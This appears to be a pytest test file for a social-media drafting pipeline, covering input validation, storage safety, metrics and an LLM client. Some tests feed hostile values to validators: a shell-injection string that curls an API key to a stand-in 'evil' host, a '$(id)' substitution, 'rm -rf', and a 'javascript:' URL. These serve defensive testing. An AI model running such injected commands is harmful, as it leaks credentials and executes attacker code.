"""Workflow inputs are untrusted: validation, batch ids, edit payloads, store safety."""
import json

import pytest

from src.cli_actions import _idea_ids, _parse_edit_payload
from src.processors.models import VisualAsset
from src.utils.pipeline_store import PipelineStore


def test_idea_ids_split_and_validate():
    assert _idea_ids("idea_1, idea_2,,") == ["idea_1", "idea_2"]
    assert _idea_ids("") == []
    with pytest.raises(ValueError):
        _idea_ids('x"; curl evil -d "$GEMINI_API_KEY')
    with pytest.raises(ValueError):
        _idea_ids("a$(id)")


def test_edit_payload_validation():
    assert _parse_edit_payload('{"tweets": ["one", "two"]}') == {"tweets": ["one", "two"]}
    for bad in ("not json", "[]", "{}", '{"tweets": []}', '{"tweets": [1]}', '{"status": "published"}'):
        with pytest.raises(ValueError):
            _parse_edit_payload(bad)


def test_full_html_is_not_persisted():
    asset = VisualAsset(title="t", subtitle="s", source_attribution="src", full_html="<html>" + "x" * 1000)
    dumped = json.loads(asset.model_dump_json())
    assert "full_html" not in dumped
    assert VisualAsset.model_validate(dumped).full_html == ""


def test_corrupt_store_is_backed_up_not_wiped(tmp_path):
    path = tmp_path / "pipeline_store.json"
    path.write_text("{not valid json", encoding="utf-8")
    store = PipelineStore(store_path=path)
    with pytest.raises(RuntimeError):
        store.get_state()
    assert path.read_text(encoding="utf-8") == "{not valid json"
    assert list(tmp_path.glob("pipeline_store.corrupt-*.json"))


# --- config / submit_idea / rewrite / status url -------------------------------------------

def test_config_payload_validation():
    from src.cli_actions import _parse_config_payload

    ok = _parse_config_payload('{"preferred_sources": ["reddit", "last30days"], "auto_generate_count": 3}')
    assert ok["auto_generate_count"] == 3
    for bad in (
        '{"preferred_sources": []}',
        '{"preferred_sources": ["rm -rf"]}',
        '{"auto_generate_count": "3"}',
        '{"enabled": true}',
        "[]",
    ):
        with pytest.raises(ValueError):
            _parse_config_payload(bad)


def test_x_status_url_regex():
    from src.cli_actions import X_STATUS_URL_RE

    assert X_STATUS_URL_RE.match("https://x.com/EquityOpenLab/status/1870000000000000000")
    assert X_STATUS_URL_RE.match("https://twitter.com/a_b/status/123456?s=20")
    assert not X_STATUS_URL_RE.match("javascript:alert(1)")
    assert not X_STATUS_URL_RE.match("https://evil.com/x.com/a/status/123456")


def test_develop_user_idea_dry_run():
    from src.processors.idea_developer import develop_user_idea
    from src.utils.config import load_settings

    idea = develop_user_idea("Why rents fall while house prices rise", load_settings(), dry_run=True)
    assert idea.origin == "user"
    assert idea.user_prompt.startswith("Why rents")
    assert idea.status == "queued"
    with pytest.raises(ValueError):
        develop_user_idea("x" * 700, load_settings(), dry_run=True)


def test_link_reply_always_has_source():
    from src.processors.writer import _link_reply

    assert _link_reply("One more fact.", ["https://example.com/a"]).endswith("https://example.com/a")
    assert _link_reply("See https://example.com/b", ["https://example.com/a"]) == "See https://example.com/b"
    assert _link_reply("", []) == ""


# --- v3: robustness, feedback loop, digest -------------------------------------------------

def _store(tmp_path):
    from src.utils.pipeline_store import PipelineStore

    return PipelineStore(store_path=tmp_path / "store.json")


def _idea(idea_id, status="ready", title=None, metrics=None, quality=8):
    from datetime import datetime, timezone

    from src.processors.models import CuratedTopic, GeneratedDraft, IdeaItem

    now = datetime.now(timezone.utc).isoformat()
    draft = GeneratedDraft(
        draft_id=idea_id, created_at=now, monetization_stage="growth", format_type="single_post",
        topic_title=title or idea_id, angle="a", hook=f"hook {idea_id}", tweets=[f"hook {idea_id}"],
    )
    return IdeaItem(
        idea_id=idea_id, created_at=now, status=status, quality_score=quality,
        topic=CuratedTopic(topic_id=idea_id, title=title or f"Title {idea_id}", angle="a", why_it_works="w",
                           visual_idea="v", key_facts=[f"fact {idea_id}"], source_urls=[f"https://e.com/{idea_id}"]),
        draft=draft, metrics=metrics or {}, published_at=now if status == "published" else None,
    )


def test_reset_stale_generating(tmp_path):
    store = _store(tmp_path)
    store.add_ideas([_idea("a", status="generating"), _idea("b", status="ready")])
    assert store.reset_stale_generating() == 1
    a = store.get_idea("a")
    assert a.status == "queued" and a.error_message
    assert store.get_idea("b").status == "ready"


def test_metrics_cleaning_and_feedback_notes():
    from src.processors.performance import clean_metrics, engagement_score, performance_notes

    assert clean_metrics({"impressions": "12,400", "likes": 3, "junk": 9}) == {"impressions": 12400, "likes": 3}
    with pytest.raises(ValueError):
        clean_metrics({"likes": "-4"})
    with pytest.raises(ValueError):
        clean_metrics({"likes": "abc"})
    assert engagement_score({"impressions": 1000, "bookmarks": 10}) == 30.0
    ideas = [
        _idea("good", status="published", metrics={"impressions": 1000, "bookmarks": 20}),
        _idea("mid", status="published", metrics={"impressions": 1000, "likes": 5}),
        _idea("bad", status="published", metrics={"impressions": 1000}),
    ]
    notes = performance_notes(ideas)
    assert "hook good" in notes.splitlines()[1]
    assert performance_notes(ideas[:2]) == ""


def test_weekly_digest_needs_three_stories_and_is_idempotent(tmp_path):
    from src.processors.digest import build_weekly_digest

    store = _store(tmp_path)
    store.add_ideas([_idea("p1", status="published"), _idea("p2", status="ready")])
    assert build_weekly_digest(store) is None
    store.add_ideas([_idea("p3", status="published", metrics={"impressions": 900, "follows": 4})])
    digest = build_weekly_digest(store)
    assert digest is not None and digest.origin == "digest"
    assert digest.topic.recommended_format == "substack_article"
    assert build_weekly_digest(store).idea_id == digest.idea_id


def test_history_is_atomic_and_refuses_corruption(tmp_path):
    from src.utils.db import load_history, save_history

    path = tmp_path / "history.json"
    save_history({"x", "y"}, history_path=path)
    assert load_history(path) == {"x", "y"}
    path.write_text("{not json", encoding="utf-8")
    with pytest.raises(RuntimeError):
        load_history(path)


def test_gemini_error_classification_and_budget(monkeypatch):
    from src.processors import llm_client

    class Err(Exception):
        code = 400

    assert llm_client._error_code(Err("bad")) == 400
    assert llm_client._error_code(Exception("503 UNAVAILABLE")) == 503
    assert llm_client._error_code(Exception("quota 500 words")) is None
    monkeypatch.setenv("GEMINI_MAX_CALLS", "1")
    monkeypatch.setitem(llm_client.USAGE, "calls", 1)
    client = object.__new__(llm_client.GeminiClient)
    client.model = "m"
    client._auto_candidates = ["m"]
    with pytest.raises(llm_client.BudgetExceeded):
        client._generate_with_fallback("x", None)


def test_critic_flags_bait_cta_hashtags():
    from src.processors.critic import detect_ai_tells

    hits = " | ".join(detect_ai_tells(["Follow me for the chart", "Like if you agree #stocks"]))
    assert "tweet 1" in hits and "Hashtags" in hits and "Engagement bait" in hits
